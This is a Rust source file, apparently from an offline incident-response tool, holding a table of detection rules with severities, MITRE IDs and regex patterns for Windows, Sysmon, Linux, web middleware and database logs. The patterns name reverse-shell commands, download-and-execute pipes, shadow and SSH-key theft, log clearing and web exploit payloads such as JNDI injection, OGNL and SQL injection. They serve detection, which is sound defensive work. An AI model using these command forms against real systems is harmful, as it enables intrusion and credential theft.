//! 统一检测/溯源规则表（A4 规则统一）：config.db::trace_rule 优先，内置表兜底（未初始化/库异常）。
//! 借鉴 Hayabusa/Sigma 的「规则分级 + 技术标注 + 时间线」思路，规则与文案全部自研、离线运行；
//! 供 windows/linux/middleware 证据构建与 trace 引擎共用。
//! DB 载入的字符串泄漏为 'static 以维持既有 `&'static Rule` 签名（泄漏量受重载次数约束，可忽略）。

use std::sync::{Mutex, OnceLock};

#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
pub enum Sev {
    Low,
    Medium,
    High,
    Critical,
}

impl Sev {
    pub fn label(self) -> &'static str {
        match self {
            Sev::Critical => "严重",
            Sev::High => "高危",
            Sev::Medium => "中危",
            Sev::Low => "低危",
        }
    }

    fn from_label(s: &str) -> Sev {
        match s {
            "严重" => Sev::Critical,
            "高危" => Sev::High,
            "低危" => Sev::Low,
            _ => Sev::Medium,
        }
    }
}

enum Scope {
    /// Windows：事件 ID 命中（event_id≠0）；event_id=0 且带 re 时为任意行文本命中
    Win { event_id: u16, re: Option<&'static str> },
    /// Linux：source 相符（"*" 任意来源）且文本命中（"(?s)^" 表示该来源全量关注）
    Linux { source: &'static str, re: &'static str },
    /// 中间件：URI/UA 拼接文本命中
    Mw(&'static str),
    /// 数据库模块（M16）：事件文本（source/kind/program/summary/content 拼接）命中
    Db(&'static str),
    /// 主机取证（Q6）：desc_kind/parser/message 拼接文本命中
    Fs(&'static str),
    /// EDR 行为库（E8）：合成行为行文本命中（外联行/进程创建行/伪装标志行，edr::analysis::build_tag_rows）
    Edr(&'static str),
}

pub struct Rule {
    pub id: &'static str,
    pub title: &'static str,
    pub severity: Sev,
    pub mitre: &'static str,
    /// 空串=纯打标；T1~T6/L1~L4=可支撑该攻击类型定性（trace 引擎消费）
    pub attack_type: &'static str,
    /// ATT&CK 战术标注（initial-access/execution/persistence/...）
    pub kill_chain: &'static str,
    scope: Scope,
}

/// 内置兜底表：与 config.db 种子逐条对应（正则逐字一致）；库可用时以库为准
const RULES: &[Rule] = &[
    // ---- Windows ----
    Rule { id: "w-audit-clear", title: "审计日志清除", severity: Sev::Critical, mitre: "T1070.001", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Win { event_id: 1102, re: None } },
    Rule { id: "w-mimikatz", title: "凭据转储工具特征（mimikatz/lsass dump）", severity: Sev::Critical, mitre: "T1003", attack_type: "", kill_chain: "credential-access", scope: Scope::Win { event_id: 0, re: Some(r"(?i)mimikatz|sekurlsa|lsass.*(dump|procdump)|comsvcs\.dll|minidump") } },
    Rule { id: "w-acct-create", title: "新建账户", severity: Sev::High, mitre: "T1136", attack_type: "", kill_chain: "persistence", scope: Scope::Win { event_id: 4720, re: None } },
    Rule { id: "w-service-install", title: "新装服务（可能的持久化）", severity: Sev::High, mitre: "T1543.003", attack_type: "", kill_chain: "persistence", scope: Scope::Win { event_id: 7045, re: None } },
    Rule { id: "w-logon-fail", title: "登录失败（爆破/口令猜测）", severity: Sev::High, mitre: "T1110", attack_type: "T1", kill_chain: "initial-access", scope: Scope::Win { event_id: 4625, re: None } },
    Rule { id: "w-ps-encoded", title: "PowerShell 加密/下载执行命令", severity: Sev::High, mitre: "T1059.001", attack_type: "", kill_chain: "execution", scope: Scope::Win { event_id: 0, re: Some(r"(?i)-encodedcommand|-enc\b|frombase64string|downloadstring|invoke-expression|\biex\b|invoke-webrequest|-nop\b|-w\s+hidden") } },
    Rule { id: "w-proc-suspicious", title: "可疑进程创建（信息收集/账户操作/持久化命令）", severity: Sev::High, mitre: "T1059", attack_type: "", kill_chain: "execution", scope: Scope::Win { event_id: 4688, re: Some(r"(?i)net\s+user|net\s+localgroup|whoami|tasklist|netstat\s+-an|reg\s+add|schtasks|sc\s+create|netsh\s+|wmic\s+|vssadmin|bcdedit|wevtutil") } },
    Rule { id: "w-acct-lock", title: "账户锁定（爆破佐证）", severity: Sev::Medium, mitre: "T1110", attack_type: "T1", kill_chain: "initial-access", scope: Scope::Win { event_id: 4740, re: None } },
    Rule { id: "w-acct-reset", title: "用户账户密码重置", severity: Sev::Medium, mitre: "T1098", attack_type: "", kill_chain: "persistence", scope: Scope::Win { event_id: 4724, re: None } },
    Rule { id: "w-acct-enable", title: "启用用户账户", severity: Sev::Medium, mitre: "T1098", attack_type: "", kill_chain: "persistence", scope: Scope::Win { event_id: 4722, re: None } },
    Rule { id: "w-acct-delete", title: "删除用户账户", severity: Sev::Medium, mitre: "T1531", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Win { event_id: 4726, re: None } },
    Rule { id: "w-net-logon", title: "网络/远程登录成功", severity: Sev::Medium, mitre: "T1021", attack_type: "", kill_chain: "initial-access", scope: Scope::Win { event_id: 4624, re: None } },
    Rule { id: "w-special-logon", title: "特殊权限登录（4672）", severity: Sev::Medium, mitre: "T1134", attack_type: "", kill_chain: "privilege-escalation", scope: Scope::Win { event_id: 4672, re: None } },
    Rule { id: "w-rdp", title: "RDP 远程连接", severity: Sev::Medium, mitre: "T1021.001", attack_type: "T1", kill_chain: "initial-access", scope: Scope::Win { event_id: 0, re: None } },
    Rule { id: "w-hidden-acct", title: "隐藏/克隆账户痕迹", severity: Sev::Critical, mitre: "T1136", attack_type: "", kill_chain: "persistence", scope: Scope::Win { event_id: 0, re: Some(r"隐藏账户|克隆账户") } },
    Rule { id: "w-wmi-subscription", title: "WMI 永久事件订阅（无文件持久化）", severity: Sev::High, mitre: "T1546.003", attack_type: "", kill_chain: "persistence", scope: Scope::Win { event_id: 0, re: Some(r"(?i)WMI\s*订阅|__CommandLineEventConsumer|__ActiveScriptEventConsumer|__EventFilter") } },
    Rule { id: "w-mssql-danger", title: "MSSQL 高危语句（xp_cmdshell/sp_oacreate/clr）", severity: Sev::Critical, mitre: "T1059", attack_type: "T2", kill_chain: "execution", scope: Scope::Win { event_id: 0, re: Some(r"(?i)xp_cmdshell|sp_oacreate|sp_addextendedproc|openrowset|alter\s+assembly") } },
    // ---- Windows 补充高价值事件（P1-3）：Security 审计策略/日志清除/管理组/计划任务/显式凭据/Kerberos/DCSync/共享 ----
    Rule { id: "w-audit-policy-change", title: "审计策略被篡改（4719/4907）", severity: Sev::High, mitre: "T1562.002", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Win { event_id: 0, re: Some(r"(?i)审计策略.*(更改|变更)|EventID\s+(4719|4907)|audit policy.*chang") } },
    Rule { id: "w-log-cleared-sys", title: "系统日志被清除（104/1100）", severity: Sev::High, mitre: "T1070.001", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Win { event_id: 0, re: Some(r"(?i)EventID\s+(104|1100)|日志文件被清除|event log.*cleared") } },
    Rule { id: "w-admin-group-add", title: "加入特权组（4728/4732/4756）", severity: Sev::High, mitre: "T1098", attack_type: "", kill_chain: "privilege-escalation", scope: Scope::Win { event_id: 0, re: Some(r"(?i)EventID\s+(4728|4732|4756)|added to.*(admin|security-enabled)|加入安全组") } },
    Rule { id: "w-sched-task", title: "计划任务创建/更新（4698/4702）", severity: Sev::High, mitre: "T1053.005", attack_type: "", kill_chain: "persistence", scope: Scope::Win { event_id: 0, re: Some(r"(?i)EventID\s+(4698|4702)|scheduled task.*(creat|updat)") } },
    Rule { id: "w-explicit-creds", title: "显式凭据登录（4648，横向佐证）", severity: Sev::Medium, mitre: "T1078", attack_type: "", kill_chain: "lateral-movement", scope: Scope::Win { event_id: 0, re: Some(r"(?i)EventID\s+4648|explicit credential") } },
    Rule { id: "w-kerberoasting", title: "Kerberos 服务票据异常（4769 RC4/大量请求，疑 Kerberoasting）", severity: Sev::High, mitre: "T1558.003", attack_type: "", kill_chain: "credential-access", scope: Scope::Win { event_id: 0, re: Some(r"(?i)EventID\s+4769.*0x17|kerberoast") } },
    Rule { id: "w-asrep-roast", title: "Kerberos 预认证失败（4768/4771，疑 AS-REP Roasting）", severity: Sev::Medium, mitre: "T1558.004", attack_type: "", kill_chain: "credential-access", scope: Scope::Win { event_id: 0, re: Some(r"(?i)EventID\s+(4768|4771).*(0x12|0x18)|as-rep") } },
    Rule { id: "w-dcsync", title: "DCSync 目录复制（4662 DS-Replication）", severity: Sev::Critical, mitre: "T1003.006", attack_type: "", kill_chain: "credential-access", scope: Scope::Win { event_id: 0, re: Some(r"(?i)EventID\s+4662.*(1131f6a|replicat)|dcsync") } },
    Rule { id: "w-share-access", title: "敏感共享访问（5140/5145，疑横向）", severity: Sev::Medium, mitre: "T1021.002", attack_type: "T3", kill_chain: "lateral-movement", scope: Scope::Win { event_id: 0, re: Some(r"(?i)EventID\s+(5140|5145)|\\\\.*\\(ADMIN|IPC|C)\$") } },
    Rule { id: "w-defender-threat", title: "Windows Defender 检出/移除威胁（5001/5007/1116/1117）", severity: Sev::High, mitre: "T1562.001", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Win { event_id: 0, re: Some(r"(?i)EventID\s+(1116|1117|5001|5007)|defender.*(detect|threat|disabl)") } },
    // ---- Sysmon（provider=Microsoft-Windows-Sysmon / Linux-Sysmon；summary 带 [Sysmon] 前缀，event_id=0 走文本锚定避免与 Security ID 撞号）----
    Rule { id: "sysmon-net-suspicious", title: "Sysmon 可疑外联（EventID 3，解释器/临时目录进程联网）", severity: Sev::High, mitre: "T1071", attack_type: "", kill_chain: "command-and-control", scope: Scope::Win { event_id: 0, re: Some(r"(?i)\[Sysmon\] 网络连接.*(powershell|cmd\.exe|rundll32|regsvr32|mshta|wscript|cscript|\\temp\\|\\tmp\\|/tmp/|certutil)") } },
    Rule { id: "sysmon-inject", title: "Sysmon 进程注入/凭据访问（EventID 8 远程线程 / 10 访问 lsass）", severity: Sev::Critical, mitre: "T1055", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Win { event_id: 0, re: Some(r"(?i)\[Sysmon\] (远程线程注入|进程访问.*lsass\.exe)") } },
    Rule { id: "sysmon-proc-lolbin", title: "Sysmon LOLBin/可疑进程创建（EventID 1）", severity: Sev::High, mitre: "T1059", attack_type: "", kill_chain: "execution", scope: Scope::Win { event_id: 0, re: Some(r"(?i)\[Sysmon\] 进程创建.*(certutil|bitsadmin|mshta|regsvr32\s|rundll32.*javascript|wmic\s+process|-encodedcommand|frombase64|downloadstring|/c\s+echo)") } },
    Rule { id: "sysmon-dns-suspicious", title: "Sysmon DNS 查询可疑域（EventID 22 dnslog/动态域）", severity: Sev::Medium, mitre: "T1071.004", attack_type: "", kill_chain: "command-and-control", scope: Scope::Win { event_id: 0, re: Some(r"(?i)\[Sysmon\] DNS 查询.*(dnslog|ceye\.io|interact\.sh|burpcollaborator|ngrok|\.top\b|\.xyz\b)") } },
    Rule { id: "sysmon-reg-persist", title: "Sysmon 注册表持久化（EventID 13 Run 键/服务）", severity: Sev::High, mitre: "T1547.001", attack_type: "", kill_chain: "persistence", scope: Scope::Win { event_id: 0, re: Some(r"(?i)\[Sysmon\] 注册表.*(\\CurrentVersion\\Run|\\Services\\.*\\ImagePath|UserInit|\\Winlogon\\Shell)") } },
    // ---- Linux ----
    // EVD-01：原 (?s)^「该来源全量关注」形态在定性层被当阳性检出——任何 Linux 批次都会产出
    // L2 Webshell（高）/L3 持久化 误报。改为锚定判据（采集器 Webshell 标记/可疑文件名/
    // 多公钥/security 文件近期变更/临时目录可执行证据）
    Rule { id: "l-webshell", title: "Webshell 检出", severity: Sev::Critical, mitre: "T1505.003", attack_type: "L2", kill_chain: "execution", scope: Scope::Linux { source: "LinuxFilesinfo", re: r"(?i)webshell[^\n]{0,120}\.(?:php|jsp|jspx|asp|aspx|asa|cer|ashx)\b|(?:^|/)(?:cmd|shell|hack|door|backdoor|godzilla|behinder|chopper|c99|r57|b374k|antsword|ice_scorpion|wsoupload)[-_a-z0-9]*\.(?:php|jsp|jspx|asp|aspx|asa|cer|ashx)" } },
    Rule { id: "l-ssh-fail", title: "SSH 登录失败（爆破/口令猜测）", severity: Sev::High, mitre: "T1110", attack_type: "L1", kill_chain: "initial-access", scope: Scope::Linux { source: "UserLoginInfo", re: r"(?i)failed|invalid|失败" } },
    Rule { id: "l-ssh-ok", title: "SSH 登录成功", severity: Sev::Medium, mitre: "T1021.004", attack_type: "L1", kill_chain: "initial-access", scope: Scope::Linux { source: "UserLoginInfo", re: r"(?i)accepted|成功" } },
    Rule { id: "l-authkey", title: "授权公钥异常（多公钥并存，可能的持久化后门）", severity: Sev::High, mitre: "T1098.004", attack_type: "L3", kill_chain: "persistence", scope: Scope::Linux { source: "authorized_keysFileInfo", re: r"(?s)ssh-[a-z0-9-]+[^\n]{0,900}\n[^\n]{0,80}ssh-[a-z0-9-]+" } },
    Rule { id: "l-sudo", title: "sudo/su 提权", severity: Sev::Medium, mitre: "T1548", attack_type: "", kill_chain: "privilege-escalation", scope: Scope::Linux { source: "UserLoginInfo", re: r"(?i)sudo|su\b" } },
    Rule { id: "l-cron-susp", title: "可疑计划任务（下载/反弹/解释器执行）", severity: Sev::High, mitre: "T1053.003", attack_type: "L3", kill_chain: "persistence", scope: Scope::Linux { source: "CronJobsInfo", re: r"(?i)(curl|wget|bash|sh\s|nc\s|ncat|python|perl)\s" } },
    Rule { id: "l-service-susp", title: "可疑 systemd 单元（指向临时目录/下载执行）", severity: Sev::High, mitre: "T1543.002", attack_type: "L3", kill_chain: "persistence", scope: Scope::Linux { source: "StartUpInfo", re: r"(?i)/tmp/|/dev/shm|curl|wget|bash -c" } },
    Rule { id: "l-tmp-elf", title: "临时/敏感目录下的 ELF 可执行文件", severity: Sev::High, mitre: "T1105", attack_type: "", kill_chain: "execution", scope: Scope::Linux { source: "LinuxFilesinfo", re: r"(?i)(/tmp/|/dev/shm)[^\n]{0,80}\bELF\b|\bELF\b[^\n]{0,80}(/tmp/|/dev/shm)" } },
    Rule { id: "l-acct-audit", title: "账户安全文件近期变更（passwd/shadow/sudoers）", severity: Sev::Medium, mitre: "T1098", attack_type: "L3", kill_chain: "persistence", scope: Scope::Linux { source: "AccountAudit", re: r"关键文件近期变更[\s\S]{0,400}/etc/(?:passwd|shadow|sudoers)" } },
    Rule { id: "l-ldpreload", title: "LD_PRELOAD 劫持（ld.so.preload 非空）", severity: Sev::Critical, mitre: "T1574.006", attack_type: "L3", kill_chain: "persistence", scope: Scope::Linux { source: "LnPersist", re: r"(?i)ld\.so\.preload" } },
    Rule { id: "l-rc-backdoor", title: "rc 文件后门（base64/下载管道/反弹）", severity: Sev::High, mitre: "T1059", attack_type: "L3", kill_chain: "persistence", scope: Scope::Linux { source: "LnPersist", re: r"(?i)base64[^|]{0,40}(\| *(ba)?sh|-d )|(curl|wget)[^|]{0,80}\|(ba)?sh|nc -e|/dev/tcp" } },
    Rule { id: "l-sudoers-nopasswd", title: "sudoers NOPASSWD 提权配置", severity: Sev::Medium, mitre: "T1548.003", attack_type: "L3", kill_chain: "privilege-escalation", scope: Scope::Linux { source: "LnPersist", re: r"(?i)nopasswd" } },
    Rule { id: "l-sshconfig-proxy", title: "ssh config 代理/跳板配置（ProxyCommand）", severity: Sev::Medium, mitre: "T1090", attack_type: "", kill_chain: "command-and-control", scope: Scope::Linux { source: "LnPersist", re: r"(?i)proxycommand" } },
    Rule { id: "l-cap-danger", title: "capabilities 危险能力（cap_setuid 等）", severity: Sev::High, mitre: "T1068", attack_type: "", kill_chain: "privilege-escalation", scope: Scope::Linux { source: "LnPersist", re: r"(?i)cap_setuid|cap_dac_read_search" } },
    Rule { id: "l-empty-password", title: "空口令账户（可直接登录）", severity: Sev::Critical, mitre: "T1078", attack_type: "", kill_chain: "initial-access", scope: Scope::Linux { source: "LnPersist", re: r"empty_password" } },
    Rule { id: "l-ptrace-off", title: "ptrace_scope 减弱（注入对抗提示）", severity: Sev::Low, mitre: "T1574", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Linux { source: "LnPersist", re: r"(?i)ptrace_scope" } },
    Rule { id: "l-hidden-proc", title: "隐藏进程差集（ps/top 枚举与 /proc 不一致）", severity: Sev::Critical, mitre: "T1014", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Linux { source: "LnPersist", re: r"hidden_proc" } },
    Rule { id: "l-exe-deleted", title: "进程映像已删除（运行中恶意程序自删）", severity: Sev::High, mitre: "T1070.004", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Linux { source: "ProcessesInfo", re: r"\(deleted\)" } },
    Rule { id: "l-tunnel", title: "隧道/内网穿透特征（ssh 转发/穿透工具）", severity: Sev::High, mitre: "T1090", attack_type: "", kill_chain: "command-and-control", scope: Scope::Linux { source: "*", re: r"\bssh\b[^|]{0,80}\s-[A-Z]*[DLR][A-Z]*(\s|$|\d)|(?i:\b(frpc|frps|earthworm|regeorg|suo5|chisel|gost)\b|\bnps\b)" } },
    Rule { id: "l-iptables-redirect", title: "iptables 端口复用/流量劫持规则（REDIRECT/DNAT）", severity: Sev::High, mitre: "T1090", attack_type: "", kill_chain: "command-and-control", scope: Scope::Linux { source: "LnPersist", re: r"(?i)-j\s+(REDIRECT|DNAT)" } },
    Rule { id: "l-hosts-block", title: "hosts 屏蔽安全厂商域名（致盲杀软升级）", severity: Sev::Medium, mitre: "T1562.001", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Linux { source: "LnPersist", re: r"(?i)(127\.0\.0\.1|0\.0\.0\.0)\s+\S*(microsoft|windowsupdate|kaspersky|mcafee|symantec|eset|nod32|avira|huorong|qihoo|360|kingsoft|rising|antivirus|avast|avg)\S*" } },
    Rule { id: "l-hist-susp", title: "命令历史中的下载/加执行痕迹", severity: Sev::Medium, mitre: "T1204", attack_type: "", kill_chain: "execution", scope: Scope::Linux { source: "CommandHistory", re: r"(?i)(curl|wget|chmod\s+\+x|nc\s+-e|bash.*http)" } },
    // 批次3：Linux 凭据访问 / 日志清除 / 出站横向（命令历史是主要证据面）
    Rule { id: "l-cred-access", title: "凭据窃取（读 shadow/密钥/mimipenguin）", severity: Sev::High, mitre: "T1003.008", attack_type: "", kill_chain: "credential-access", scope: Scope::Linux { source: "CommandHistory", re: r"(?i)(cat|cp|less|vi|nano|strings)\s+[^\n]{0,40}/etc/shadow|mimipenguin|\bunshadow\b|\bjohn\b|hashcat|/\.ssh/id_(rsa|ed25519|dsa)\b|gcore\s" } },
    Rule { id: "l-log-clear", title: "日志/历史清除（反取证）", severity: Sev::High, mitre: "T1070", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Linux { source: "CommandHistory", re: r"(?i)history\s+-c|unset\s+histfile|export\s+histfile=/dev/null|rm\s+[^\n]{0,40}\.bash_history|>\s*/var/log/(secure|auth\.log|wtmp|btmp|messages)|truncate\s+-s\s*0\s+/var/log|shred\s" } },
    Rule { id: "l-outbound-lateral", title: "出站横向移动（ssh/scp 外连其他主机）", severity: Sev::Medium, mitre: "T1021.004", attack_type: "", kill_chain: "lateral-movement", scope: Scope::Linux { source: "CommandHistory", re: r"(?i)\bssh\s+[a-z0-9._-]+@|\bscp\s+[^\n]{0,60}@|\bsshpass\s+-p" } },
    Rule { id: "l-reverse-shell", title: "反弹 shell 命令痕迹", severity: Sev::Critical, mitre: "T1059.004", attack_type: "", kill_chain: "execution", scope: Scope::Linux { source: "CommandHistory", re: r"(?i)bash\s+-i\s+>&\s*/dev/tcp/|/dev/tcp/[0-9]|nc\s+[^\n]{0,30}-e\s+/bin/(ba)?sh|python[0-9]?\s+-c\s+[^\n]{0,80}(socket|pty\.spawn)|mkfifo\s[^\n]{0,40}\|\s*(ba)?sh" } },
    // ---- 中间件 ----
    Rule { id: "m-scanner-ua", title: "扫描器/攻击工具 UA", severity: Sev::Critical, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)sqlmap|nmap|nessus|havij|acunetix|dirbuster|gobuster|nikto|masscan|zgrab|w3af|netsparker|wpscan|openvas|burpsuite|xray|goby|nuclei") },
    Rule { id: "m-sqli", title: "SQL 注入特征 URI", severity: Sev::Critical, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)union.{0,20}select|select.{0,20}from.{0,20}information_schema|sleep\(\d|benchmark\(|or\s+1=1|'--|;\s*drop\s+table") },
    Rule { id: "m-traversal", title: "路径穿越特征 URI", severity: Sev::High, mitre: "T1083", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(\.\./){2,}|%2e%2e%2f|/etc/passwd|boot\.ini|win\.ini") },
    Rule { id: "m-webshell-path", title: "疑似 Webshell 路径", severity: Sev::Critical, mitre: "T1505.003", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)[/\\](cmd|shell|hack|webshell|hackshell|c99|r57|b374k|cmd8|111|90sec|tool)\.(aspx?|jsp|php)\b|(?i)\b(1|cmd|shell)\.aspx\b") },
    Rule { id: "m-rce-probe", title: "RCE/命令执行探测 URI", severity: Sev::High, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)(cmd|command|exec)=.*(whoami|id|uname|net%20user|ipconfig)|\beval\(|assert\(|system\(") },
    Rule { id: "m-file-upload", title: "敏感文件上传/写入", severity: Sev::High, mitre: "T1105", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)\.(jsp|aspx|ashx|war)\b.*(upload|uploadfile|filemanager|kindeditor|ueditor)") },
    Rule { id: "m-probe-path", title: "敏感路径探测", severity: Sev::Medium, mitre: "T1083", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)/(\.git|\.svn|\.env|phpinfo|actuator|druid|console)/?|backup\.(sql|zip|rar)|\.(bak|old)\b") },
    Rule { id: "m-memshell-inject-uri", title: "内存马注入器访问特征", severity: Sev::Critical, mitre: "T1505.003", attack_type: "T4", kill_chain: "persistence", scope: Scope::Mw(r"(?i)[/\\](inject|memshell|memoryshell|regfilter|addservlet|injectfilter|loadclass)\.(jsp|jspx|war)\b") },
    // 批次3：Java/框架 Nday 利用特征（Log4Shell/OGNL/Shiro/Fastjson/Spring/XXE/SSRF）
    Rule { id: "m-log4shell", title: "Log4Shell JNDI 注入（CVE-2021-44228）", severity: Sev::Critical, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)\$\{jndi:(ldap|ldaps|rmi|dns|iiop|nis|corba)|\$\{(lower|upper|env|sys|java):|\$\{::-j") },
    Rule { id: "m-ognl-struts", title: "OGNL/Struts2 表达式注入", severity: Sev::Critical, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)%\{.*ognl|\(#.*(context|_memberaccess|processbuilder)|multipart/form-data.*%\{|redirect:\$\{|action:\$\{") },
    Rule { id: "m-shiro", title: "Shiro rememberMe 反序列化探测", severity: Sev::High, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)rememberme=|shiro") },
    Rule { id: "m-fastjson", title: "Fastjson/Jackson 反序列化（@type/autotype）", severity: Sev::Critical, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r#"(?i)@type.{0,40}(rmi|ldap|jndi|jdbcrowset|templatesimpl|bcel)|["']@type["']\s*:"#) },
    Rule { id: "m-spring", title: "Spring 利用（classLoader/SpEL/Cloud Function）", severity: Sev::Critical, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)class\.module\.classloader|spring\.cloud\.function\.routing-expression|T\(java\.lang\.runtime\)|#\{.*t\(java") },
    Rule { id: "m-xxe", title: "XXE 外部实体注入探测", severity: Sev::High, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)<!doctype.{0,60}<!entity|<!entity.{0,40}system|file:///etc/|php://filter") },
    Rule { id: "m-ssrf-metadata", title: "SSRF 云元数据/内网探测", severity: Sev::High, mitre: "T1190", attack_type: "T4", kill_chain: "initial-access", scope: Scope::Mw(r"(?i)169\.254\.169\.254|/latest/meta-data/|metadata\.google|100\.100\.100\.200|/computeMetadata/|dict://|gopher://") },
    // ---- 数据库（M16，工厂模块：新数据库源共用该族规则文本匹配）----
    Rule { id: "d-scanner-program", title: "数据库扫描/爆破客户端特征", severity: Sev::Critical, mitre: "T1046", attack_type: "", kill_chain: "discovery", scope: Scope::Db(r"(?i)fscan|zgrab|masscan|nmap|hydra|medusa|sqlmap") },
    Rule { id: "d-java-backdoor", title: "数据库内 Java 后门特征（JAVA SOURCE/命令执行）", severity: Sev::Critical, mitre: "T1500", attack_type: "", kill_chain: "persistence", scope: Scope::Db(r"(?i)runtime\.getruntime\(\)\.exec|as\s+language\s+java\s+name|create\s+or\s+replace\s+(and\s+compile\s+)?java") },
    Rule { id: "d-shell-program", title: "监听连接来自命令行程序（异常客户端）", severity: Sev::High, mitre: "T1059", attack_type: "", kill_chain: "execution", scope: Scope::Db(r"(?i)\b(cmd\.exe|powershell(\.exe)?|/bin/(ba)?sh|python[23]?)\b") },
    Rule { id: "d-scheduler-cmd", title: "调度任务执行系统命令（外联/反弹）", severity: Sev::High, mitre: "T1053", attack_type: "", kill_chain: "execution", scope: Scope::Db(r"(?i)(dbms_scheduler|dbms_job).*?(curl|wget|base64|nc\s+-e|/dev/tcp)|(curl|wget|base64|nc\s+-e).*?(dbms_scheduler|dbms_job)") },
    Rule { id: "d-utl-danger", title: "危险 PL/SQL 包调用（UTL_FILE/DBMS_JAVA 等）", severity: Sev::High, mitre: "T1059", attack_type: "", kill_chain: "execution", scope: Scope::Db(r"(?i)\bdbms_java\b|\butl_file\b|\bextproc\b") },
    Rule { id: "d-audit-off", title: "审计关闭迹象", severity: Sev::Medium, mitre: "T1562.002", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Db(r"(?i)audit_trail\s*=\s*(none|false|os, false)|no\s+audit\s+(trail|option)") },
    // ---- D1 数据库攻击演练新增 ----
    Rule { id: "d-db-brute", title: "数据库弱口令爆破（认证失败）", severity: Sev::High, mitre: "T1110", attack_type: "", kill_chain: "credential-access", scope: Scope::Db(r"(?i)access denied for user|password authentication failed|ora-01017") },
    Rule { id: "d-sqli-statement", title: "SQL 注入语句特征", severity: Sev::Critical, mitre: "T1190", attack_type: "", kill_chain: "initial-access", scope: Scope::Db(r"(?i)union\s+select|information_schema|into\s+outfile|load_file\s*\(|sleep\s*\(\s*\d|benchmark\s*\(") },
    Rule { id: "d-db-backdoor-account", title: "建后门账号/授权提权语句", severity: Sev::Critical, mitre: "T1136", attack_type: "", kill_chain: "persistence", scope: Scope::Db(r"(?i)create\s+user\s+\S|grant\s+[^;]{0,120}(all|dba)") },
    Rule { id: "d-pg-copy-program", title: "PG COPY TO PROGRAM / 敏感文件读取（命令执行）", severity: Sev::Critical, mitre: "T1059", attack_type: "", kill_chain: "execution", scope: Scope::Db(r"(?i)copy\s*\(.*to\s+program|pg_read_file|pg_ls_dir|lo_import") },
    Rule { id: "d-redis-rce-config", title: "Redis CONFIG SET dir/dbfilename（写文件利用链）", severity: Sev::Critical, mitre: "T1105", attack_type: "", kill_chain: "execution", scope: Scope::Db(r"(?i)config\s+set\s+(dir|dbfilename)") },
    Rule { id: "d-redis-flush", title: "Redis 全库清空（破坏/清痕）", severity: Sev::Medium, mitre: "T1485", attack_type: "", kill_chain: "impact", scope: Scope::Db(r"(?i)\bflushall\b|\bflushdb\b") },
    // ---- M19 数据库族扩展（MongoDB / vsftpd / postfix）----
    Rule { id: "d-mongo-brute", title: "MongoDB 认证失败（爆破）", severity: Sev::High, mitre: "T1110", attack_type: "", kill_chain: "credential-access", scope: Scope::Db(r"(?i)failed\s+to\s+authenticate|authentication\s+failed") },
    Rule { id: "d-mongo-backdoor-account", title: "MongoDB 建后门账号（createUser）", severity: Sev::Critical, mitre: "T1136", attack_type: "", kill_chain: "persistence", scope: Scope::Db(r#"(?i)"atype"\s*:\s*"createuser"|"command"\s*:\s*\{\s*"createuser""#) },
    Rule { id: "d-mongo-dropdb", title: "MongoDB 删库（dropDatabase 清痕/破坏）", severity: Sev::Medium, mitre: "T1485", attack_type: "", kill_chain: "impact", scope: Scope::Db(r#"(?i)"atype"\s*:\s*"dropdatabase"|"command"\s*:\s*\{\s*"dropdatabase"|"msg"\s*:\s*"dropdatabase""#) },
    Rule { id: "d-ftp-brute", title: "FTP 登录失败（爆破）", severity: Sev::High, mitre: "T1110", attack_type: "", kill_chain: "credential-access", scope: Scope::Db(r"(?i)fail\s+login:\s*client") },
    Rule { id: "d-ftp-upload", title: "FTP 文件上传落地", severity: Sev::Medium, mitre: "T1105", attack_type: "", kill_chain: "execution", scope: Scope::Db(r"(?i)ok\s+upload:\s*client") },
    Rule { id: "d-smtp-brute", title: "SMTP SASL 认证失败（爆破）", severity: Sev::High, mitre: "T1110", attack_type: "", kill_chain: "credential-access", scope: Scope::Db(r"(?i)sasl\s+\w+\s+authentication\s+failed") },
    Rule { id: "d-smtp-relay-reject", title: "SMTP 中继滥用被拒", severity: Sev::Medium, mitre: "T1190", attack_type: "", kill_chain: "initial-access", scope: Scope::Db(r"(?i)noqueue:\s*reject") },
    // ---- Q6 主机取证族（plaso 时间线：desc_kind/parser/message 拼接文本命中）----
    Rule { id: "f-ransom-file", title: "勒索文件/勒索信落地痕迹", severity: Sev::Critical, mitre: "T1486", attack_type: "T5", kill_chain: "impact", scope: Scope::Fs(r"(?i)how_to_decrypt|readme_for_decrypt|ransom|\.locked|\.encrypted|lockbit|phobos|makop|wannaren|勒索") },
    Rule { id: "f-exec-suspicious-path", title: "可疑路径执行痕迹（Prefetch/缓存）", severity: Sev::High, mitre: "T1059", attack_type: "", kill_chain: "execution", scope: Scope::Fs(r"(?i)(prefetch|syscache|shimcache).{0,160}(temp|public|appdata|programdata)") },
